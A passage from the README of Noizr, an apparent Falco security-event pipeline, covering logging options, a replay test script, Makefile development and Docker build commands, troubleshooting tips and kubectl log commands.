| `processor_settings.idle_processing_threshold_seconds` | `60` | Flush batch if no events arrive for this many seconds |

## Logging

Use `--log-level debug` to enable verbose, pretty-printed JSON output of each
incoming Falco event. Helper functions `logger.IsDebug()/IsInfo()` replace
direct checks on *logrus* levels, avoiding extra imports.

## Testing

The repo ships with `test-attack-sequence.sh` which replays a sample Falco
JSON stream. Launch all three services (receiver, processor, forwarder) then
run:

```bash
./test-attack-sequence.sh
```

You should see:
* Receiver logs each Falco event.
* Processor logs `Stored processed event …` followed by `Processed workload …`.
* Forwarder logs `forwarded event … (severity …)` and the webhook receives the JSON.

## Development

### Local Development Environment

```bash
# Start Redis in Docker
make dev-env

# Run components in development mode
make run-receiver
make run-processor
make run-forwarder
make run-console

# Stop development environment
make dev-env-stop
```

### Building Docker Images

```bash
# Build the images for this machine
make docker-build

# Build for linux/amd64 and linux/arm64, and push
make docker-push
```

## Troubleshooting

### Common Issues

1. **Redis Connection Errors**: Ensure Redis is running and accessible. Check the Redis password if authentication is enabled.

2. **OpenAI API Errors**: Verify your API key is valid and has sufficient quota.

3. **Forwarder Not Sending Events**: Check that `forwarder.enabled` is set to `true` in your config file.

4. **Falco Not Sending Events**: Verify the Falco HTTP output is correctly configured to point to your Noizr receiver endpoint.

### Viewing Logs

```bash
# View logs for each component
kubectl logs -l app=noizr-receiver
kubectl logs -l app=noizr-processor
kubectl logs -l app=noizr-forwarder
kubectl logs -l app=noizr-console
kubectl logs -l app=falco
```
